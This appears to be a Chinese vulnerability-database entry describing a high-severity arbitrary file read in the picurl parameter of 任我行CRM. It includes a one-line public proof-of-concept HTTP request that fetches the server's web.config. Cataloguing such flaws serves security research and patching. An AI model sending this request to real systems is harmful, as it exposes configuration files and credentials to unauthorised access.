---
title: 任我行CRM picurl 参数存在任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: 任我行CRM
published: '2023-03-27'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/c1e05992-74ff-41cb-a27b-80d637b2527e
biupoc_url: https://poc.biu.life/ti/FeY1ODVe8JO5lB2w7w0P8ZE9M_LbrZcrtRH-E9isgBQf3Szc5z_abgpYjRLJJ_kBYMtpr6Kc7HDpV6Gi2TCMPk1Fs-bs4oM-9KyNjJflhiiRiMw
references:
- https://stack.chaitin.com/vuldb/detail/c1e05992-74ff-41cb-a27b-80d637b2527e
---

# 任我行CRM picurl 参数存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FeY1ODVe8JO5lB2w7w0P8ZE9M_LbrZcrtRH-E9isgBQf3Szc5z_abgpYjRLJJ_kBYMtpr6Kc7HDpV6Gi2TCMPk1Fs-bs4oM-9KyNjJflhiiRiMw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：任我行CRM
- **收录日期**：2023-03-27
- **PoC 状态**：Public

## 描述

任我行CRM picurl 参数存在任意文件读取漏洞

## PoC

```http
GET /Common/PictureView1/?picurl=/web.config HTTP/1.1
```

独立文件：[`pocs/2023/2023_任我行crm-picurl-参数存在任意文件读取漏洞.http`](../../pocs/2023/2023_任我行crm-picurl-参数存在任意文件读取漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/c1e05992-74ff-41cb-a27b-80d637b2527e
